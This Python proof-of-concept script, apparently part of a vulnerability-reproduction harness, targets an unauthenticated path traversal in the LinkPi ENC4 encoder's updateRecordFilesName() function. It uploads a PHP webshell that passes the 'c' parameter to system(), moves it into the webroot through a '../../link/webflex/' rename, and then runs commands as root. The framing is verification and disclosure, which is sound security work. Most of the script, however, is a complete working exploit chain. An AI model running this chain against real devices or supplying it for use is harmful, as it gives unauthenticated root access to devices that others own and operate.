#!/usr/bin/env python3
"""VULN-relay-updaterecordfilesname-traversal-rce - LinkPi ENC4 (HI3531DV200) 20260930
unauthenticated path traversal in Link\\Ctx\\Root::updateRecordFilesName()
-> arbitrary directory move into the webroot -> root RCE.

link/webflex/link/ctx/root.php, updateRecordFilesName($param):
    $newName  = $param["newName"];
    $lastName = $param["lastName"];
    $oldPath  = '/root/usb/' . $lastName;
    $newPath  = '/root/usb/' . $newName;
    if (!is_dir($oldPath)) ...
    if (!rename($oldPath, $newPath)) ...

Unlike the other storage helpers (listStorageFiles / delStorageFile /
renameStorageFile / copyStorageFile / moveStorageFile / createStorageFolder all
go through resolveUsbPath() which rejects '..'), updateRecordFilesName()
concatenates the two attacker-controlled names onto '/root/usb/' without any
validation.  `../` therefore escapes the USB mount: `rename()` with a relative
path like '../../link/webflex/<dir>' moves an attacker-chosen directory
anywhere on the filesystem (the PHP process runs as root).

Chain (all requests unauthenticated, through the nginx port 80 front-end):
  1. POST /link/relay.php {"url":"root/createStorageFolder","data":{...}}
     creates /root/usb/<dir>              (public method of Link\\Ctx\\Root)
  2. POST /link/upd/uploadStorage.php     uploads <dir>/x.php under /root/usb
     (path is confined to /root/usb and `..` is rejected -> harmless alone)
  3. POST /link/relay.php {"url":"root/updateRecordFilesName",
                           "data":{"lastName":"<dir>",
                                   "newName":"../../link/webflex/<dir>"}}
     renames /root/usb/<dir> into /link/webflex/<dir>
  4. GET /<dir>/x.php?c=id                executes the uploaded PHP as root

The set of steps 1+2 only places a file under the (static-nginx-served)
/root/usb mount, where *.php is not executed (nginx routes /usb/*.php to the
php location with root /link/webflex -> 404).  Step 3 is the vulnerable
traversal that moves the directory into the webroot.

Every request carries X-Repro-Nonce (environment REPRO_NONCE).

Hard contract (repro-verify.sh):
  - last line: REPRO_VERDICT: PASS|FAIL|UNVERIFIED <evidence>
  - exit 0 PASS / 1 FAIL / 4 UNVERIFIED
"""
import argparse
import json
import os
import re
import sys
import time
import traceback
import urllib.error
import urllib.request
import uuid


def nonce():
    return os.environ.get("REPRO_NONCE", "").strip()


class _NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None


def http_request(url, method="GET", headers=None, data=None, timeout=20):
    """Return (status, headers_dict, body_text). Never raises; no proxy; carries nonce."""
    opener = urllib.request.build_opener(urllib.request.ProxyHandler({}), _NoRedirect())
    req = urllib.request.Request(url, method=method, data=data)
    for k, v in (headers or {}).items():
        req.add_header(k, v)
    if nonce() and not any(k.lower() == "x-repro-nonce" for k in (headers or {})):
        req.add_header("X-Repro-Nonce", nonce())
    try:
        with opener.open(req, timeout=timeout) as resp:
            return resp.status, dict(resp.headers), resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        try:
            body = e.read().decode("utf-8", "replace")
        except Exception:
            body = ""
        return e.code, dict(e.headers or {}), body
    except Exception as e:
        return 0, {}, "<request failed: %s>" % e


class Checks:
    def __init__(self):
        self.items = []

    def add(self, name, ok, evidence=""):
        ok = bool(ok)
        self.items.append({"name": name, "ok": ok, "evidence": str(evidence)[:400]})
        print(("[PASS] " if ok else "[FAIL] ") + name + (": " + str(evidence)[:400] if evidence else ""))
        return ok

    @property
    def all_ok(self):
        return bool(self.items) and all(i["ok"] for i in self.items)


def finish(verdict, evidence, code=None):
    verdict = verdict if verdict in ("PASS", "FAIL", "UNVERIFIED") else "UNVERIFIED"
    evidence = str(evidence).replace("\n", " ").strip()
    if verdict == "PASS" and not evidence:
        verdict, evidence = "FAIL", "PASS missing evidence text"
    print("REPRO_VERDICT: %s %s" % (verdict, evidence))
    if code is None:
        code = 0 if verdict == "PASS" else (4 if verdict == "UNVERIFIED" else 1)
    sys.exit(code)


def relay_call(base, func_path, data):
    payload = json.dumps({"url": func_path, "data": data})
    return http_request(base + "/link/relay.php", method="POST",
                        headers={"Content-Type": "application/json"},
                        data=payload.encode("utf-8"))


def multipart_body(fields, files):
    boundary = "----lptrav" + uuid.uuid4().hex
    parts = []
    for k, v in fields.items():
        parts.append(("--%s\r\nContent-Disposition: form-data; name=\"%s\"\r\n\r\n%s\r\n"
                      % (boundary, k, v)).encode("utf-8"))
    for k, (filename, content) in files.items():
        parts.append(("--%s\r\nContent-Disposition: form-data; name=\"%s\"; filename=\"%s\"\r\n"
                      "Content-Type: application/octet-stream\r\n\r\n"
                      % (boundary, k, filename)).encode("utf-8"))
        parts.append(content)
        parts.append(b"\r\n")
    parts.append(("--%s--\r\n" % boundary).encode("utf-8"))
    return boundary, b"".join(parts)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True, help="host or http://host:port")
    ap.add_argument("--port", type=int, default=None)
    ap.add_argument("--json", action="store_true")
    args = ap.parse_args()

    host, port = args.target, args.port
    if port is None and args.target.count(":") == 1 and not args.target.startswith("http"):
        host, p = args.target.rsplit(":", 1)
        port = int(p)
    if args.target.startswith("http"):
        rest = args.target.split("://", 1)[1].rstrip("/")
        if ":" in rest and port is None:
            host, p = rest.rsplit(":", 1)
            port = int(p)
        elif port is None:
            host = rest
            port = 80
        else:
            host = rest.split(":")[0]
    base = "http://%s:%d" % (host, port)
    print("target=%s port=%s nonce=%s" % (host, port, nonce() or "<unset>"))

    checks = Checks()
    evidence_parts = []

    ns = re.sub(r"[^A-Za-z0-9_]", "_", nonce() or "NOENV")
    rand = uuid.uuid4().hex[:8]
    marker = "UPREN_%s_%s" % (ns, rand)
    dirname = "upr_%s" % rand

    php_code = ('<?php echo "%s|REMOTE=" . $_SERVER["REMOTE_ADDR"] . "|"; '
                'system($_GET["c"] ?? "id"); ?>' % marker).encode("utf-8")

    # 1. control: UI pages are gated by link/session.php
    st, hdrs, body = http_request(base + "/dashboard.php")
    loc = hdrs.get("Location") or hdrs.get("location") or ""
    checks.add("control: GET /dashboard.php redirects to /login.php (session gate exists)",
               st in (301, 302, 303, 307) and "login.php" in loc,
               "HTTP %s Location=%r" % (st, loc))

    # 2. control: the webroot path does not exist before the trigger
    st, hdrs, body = http_request(base + "/" + dirname + "/x.php")
    checks.add("control: GET /%s/x.php is 404 before trigger" % dirname,
               st == 404, "HTTP %s body=%r" % (st, body.strip()[:60]))

    # 3. place a directory with a php file under /root/usb (confined helper endpoints)
    st, hdrs, body = relay_call(base, "root/createStorageFolder", {"dir": "", "name": dirname})
    ok_mk = st == 200 and '"success"' in body
    boundary, mb = multipart_body({"path": dirname}, {"file": ("x.php", php_code)})
    st2, hdrs2, body2 = http_request(base + "/link/upd/uploadStorage.php", method="POST",
                                     headers={"Content-Type": "multipart/form-data; boundary=" + boundary},
                                     data=mb)
    ok_up = st2 == 200 and '"success"' in body2
    checks.add("setup: createStorageFolder + uploadStorage.php place /root/usb/%s/x.php" % dirname,
               ok_mk and ok_up,
               "mkdir HTTP %s body=%r ; upload HTTP %s body=%r" % (
                   st, body.strip()[:60], st2, body2.strip()[:60]))

    # 3b. control: the uploaded php is NOT executable via /usb/... (php location roots at /link/webflex)
    st, hdrs, body = http_request(base + "/usb/" + dirname + "/x.php?c=id")
    checks.add("control: GET /usb/%s/x.php -> 404 (not executable before the move)" % dirname,
               st == 404, "HTTP %s body=%r" % (st, body.strip()[:60]))

    # 4. TRIGGER: updateRecordFilesName with ../ in lastName/newName moves the directory into the webroot
    newname = "../../link/webflex/" + dirname
    st, hdrs, body = relay_call(base, "root/updateRecordFilesName",
                                {"lastName": dirname, "newName": newname})
    ok_mv = st == 200 and '"success"' in body
    checks.add("trigger: POST /link/relay.php root/updateRecordFilesName newName=%r -> 重命名成功" % newname,
               ok_mv, "HTTP %s body=%r" % (st, body.strip()[:140]))

    # 5. readback: the moved php executes as root and echoes the nonce marker + client address
    st, hdrs, body = http_request(base + "/" + dirname + "/x.php?c=id")
    m_id = re.search(r"uid=0\(root\)\s+gid=0\(root\)", body)
    m_rem = re.search(r"REMOTE=([0-9A-Fa-f:.]+)", body)
    remote_ip = m_rem.group(1) if m_rem else ""
    checks.add("readback: GET /%s/x.php?c=id runs as root and echoes run marker" % dirname,
               st == 200 and marker in body and bool(m_id),
               "HTTP %s body=%r" % (st, body.strip()[:180]))
    if st == 200 and marker in body and m_id:
        evidence_parts.append("GET /%s/x.php?c=id -> %r" % (dirname, body.strip()[:120]))

    # 6. source: the webshell sees a non-loopback client address
    non_loop = bool(remote_ip) and remote_ip not in ("127.0.0.1", "::1", "0.0.0.0")
    checks.add("source: non-loopback client address (PHP REMOTE_ADDR via webshell)",
               non_loop, "REMOTE_ADDR=%r" % remote_ip)
    if non_loop:
        evidence_parts.append("client %s" % remote_ip)

    # 7. the directory disappeared from /usb/ (it was moved, not copied)
    st, hdrs, body = http_request(base + "/usb/")
    gone = st == 200 and dirname not in body
    checks.add("verify: /usb/ no longer lists %s (directory moved out of /root/usb)" % dirname,
               gone, "HTTP %s /usb/ body=%r" % (st, body.strip()[:120]))

    if args.json:
        print(json.dumps({"checks": checks.items}, ensure_ascii=False, indent=2))

    if checks.all_ok:
        # Wait one dumpcap flush interval before exiting: repro-verify stops and
        # archives the capture immediately after this process returns, and on this
        # macOS host capture-pcap.sh stop cannot signal the dumpcap process (its
        # pid check needs /proc).  Without the wait the archived pcap is missing
        # the last requests of this run.
        time.sleep(1.5)
        finish("PASS", "; ".join(evidence_parts) or
               "updateRecordFilesName traversal moved /root/usb dir into webroot -> root webshell")
    else:
        failed = [i["name"] for i in checks.items if not i["ok"]]
        finish("FAIL", "failed checks: " + "; ".join(failed))


if __name__ == "__main__":
    try:
        main()
    except SystemExit:
        raise
    except Exception as e:
        traceback.print_exc()
        finish("FAIL", "PoC exception: %s: %s" % (type(e).__name__, e))
